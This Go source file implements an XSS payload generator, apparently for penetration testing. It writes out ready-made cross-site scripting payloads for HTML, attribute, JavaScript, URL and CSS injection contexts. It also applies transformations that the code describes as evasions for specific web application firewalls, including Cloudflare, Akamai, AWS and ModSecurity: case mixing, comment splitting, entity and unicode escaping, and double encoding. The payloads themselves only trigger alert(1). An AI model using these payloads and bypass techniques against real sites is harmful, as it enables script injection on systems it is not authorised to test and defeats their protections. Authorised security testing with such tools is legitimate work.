// Package generator implements the restriction-aware XSS payload generator:
// context templates, WAF-specific evasion transformations, character
// restriction filters and length limits (feature parity with community database).
package generator

import (
	"sort"
	"strings"
)

// Options configures payload generation.
type Options struct {
	Context   string // html | attr | js | url | css
	WAF       string // none | generic | cloudflare | akamai | aws | modsec
	NoQuotes  bool
	NoParens  bool
	NoAngles  bool
	NoSlash   bool
	NoSemi    bool
	MaxLength int // 0 = unlimited
	Count     int // default 10
}

// Base alert(1) payloads per injection context.
var basesByContext = map[string][]string{
	"html": {
		`<svg onload=alert(1)>`,
		`<img src=x onerror=alert(1)>`,
		`<script>alert(1)</script>`,
		`<details open ontoggle=alert(1)>`,
		`<svg><animate onbegin=alert(1) attributeName=x dur=1s>`,
		`<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>`,
		`<style>@keyframes x{}</style><xss style="animation-name:x" onanimationstart="alert(1)"></xss>`,
	},
	"attr": {
		`"><svg onload=alert(1)>`,
		`' autofocus onfocus='alert(1)`,
		`"><img src=x onerror=alert(1)>`,
		`" onclick="alert(1)" x="`,
	},
	"js": {
		`";alert(1)//`,
		`';alert(1)//`,
		`-alert(1)-`,
		`;alert(1);//`,
		`${alert(1)}`,
		"alert`1`",
	},
	"url": {
		`javascript:alert(1)`,
		`data:text/html,<script>alert(1)</script>`,
		`javascript:/*--></title></style></textarea></script><svg onload=alert(1)>`,
	},
	"css": {
		`</style><script>alert(1)</script>`,
		`</style><img src=x onerror=alert(1)>`,
	},
}

// transforms applied per WAF (documented evasion classes).
var wafTransformSets = map[string][]string{
	"generic":    {"plain", "case_mix", "junk_whitespace", "comment_js"},
	"cloudflare": {"plain", "case_mix", "junk_whitespace", "entity_parens", "comment_js", "smil", "unicode_js"},
	"akamai":     {"plain", "slash_case", "case_mix", "double_encode", "unicode_js"},
	"aws":        {"plain", "double_encode", "unicode_js", "junk_whitespace", "entity_parens"},
	"modsec":     {"plain", "tag_split", "entity_parens", "comment_js", "case_mix"},
}

// Generate produces filtered, deduplicated payloads.
func Generate(opts Options) []string {
	context := strings.ToLower(strings.TrimSpace(opts.Context))
	bases, ok := basesByContext[context]
	if !ok {
		bases = basesByContext["html"]
	}
	transforms, ok := wafTransformSets[strings.ToLower(strings.TrimSpace(opts.WAF))]
	if !ok {
		transforms = wafTransformSets["generic"]
	}

	count := opts.Count
	if count <= 0 {
		count = 10
	}

	seen := map[string]bool{}
	var out []string

	for _, base := range bases {
		for _, transform := range transforms {
			variants := applyTransform(transform, base, context, opts)
			for _, v := range variants {
				if !passesRestrictions(v, opts) || seen[v] {
					continue
				}
				seen[v] = true
				out = append(out, v)
			}
		}
	}

	if len(out) > count {
		out = out[:count]
	}
	return out
}

// applyTransform returns the variants produced by one transformation.
func applyTransform(transform, base, context string, opts Options) []string {
	switch transform {
	case "plain":
		return []string{base}
	case "case_mix":
		return []string{mixCase(base)}
	case "junk_whitespace":
		return []string{
			strings.Replace(base, " ", "\t", 1),
			strings.Replace(base, ">", ">\n", 1),
		}
	case "comment_js":
		out := []string{}
		if strings.Contains(base, "alert(1)") {
			out = append(out, strings.Replace(base, "alert(1)", "alert/**/(1)", 1))
		}
		out = append(out,
			strings.Replace(base, " onload", "/**/onload", 1),
			strings.Replace(base, " onerror", "/**/onerror", 1),
			strings.Replace(base, " ontoggle", "/**/ontoggle", 1),
		)
		return out
	case "entity_parens":
		return []string{strings.Replace(base, "alert(1)", "alert&#40;1&#41;", 1)}
	case "unicode_js":
		return []string{strings.Replace(base, "alert(1)", `\u0061lert(1)`, 1)}
	case "tag_split":
		return []string{strings.Replace(base, "<script>", "<<script>alert(1)//<</script>", 1)}
	case "slash_case":
		return []string{strings.Replace(mixCase(base), " ", "/", -1)}
	case "double_encode":
		return []string{percentEncode(percentEncode(base))}
	case "backtick":
		return []string{strings.Replace(base, "alert(1)", "alert`1`", 1)}
	case "smil":
		if context == "html" {
			return []string{`<svg><animate onbegin=alert(1) attributeName=x dur=1s>`}
		}
		return nil
	}
	return []string{base}
}

// passesRestrictions filters payloads by forbidden characters and length.
func passesRestrictions(payload string, opts Options) bool {
	if opts.NoQuotes && strings.ContainsAny(payload, "'\"") {
		return false
	}
	if opts.NoParens && strings.ContainsAny(payload, "()") {
		return false
	}
	if opts.NoAngles && strings.ContainsAny(payload, "<>") {
		return false
	}
	if opts.NoSlash && strings.ContainsAny(payload, "/\\") {
		return false
	}
	if opts.NoSemi && strings.Contains(payload, ";") {
		return false
	}
	if opts.MaxLength > 0 && len(payload) > opts.MaxLength {
		return false
	}
	return true
}

func mixCase(s string) string {
	b := []byte(s)
	up := true
	for i := range b {
		if b[i] >= 'a' && b[i] <= 'z' {
			if up {
				b[i] -= 32
			}
			up = !up
		}
	}
	return string(b)
}

func percentEncode(s string) string {
	var b strings.Builder
	const hexdigits = "0123456789ABCDEF"
	for i := 0; i < len(s); i++ {
		c := s[i]
		if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') ||
			c == '-' || c == '_' || c == '.' || c == '~' {
			b.WriteByte(c)
		} else {
			b.WriteByte('%')
			b.WriteByte(hexdigits[c>>4])
			b.WriteByte(hexdigits[c&0xF])
		}
	}
	return b.String()
}

// KnownWAFs returns the supported generator WAF identifiers.
func KnownWAFs() []string {
	out := make([]string, 0, len(wafTransformSets))
	for waf := range wafTransformSets {
		out = append(out, waf)
	}
	sort.Strings(out)
	return out
}

// KnownContexts returns the supported generator contexts.
func KnownContexts() []string {
	return []string{"html", "attr", "js", "url", "css"}
}
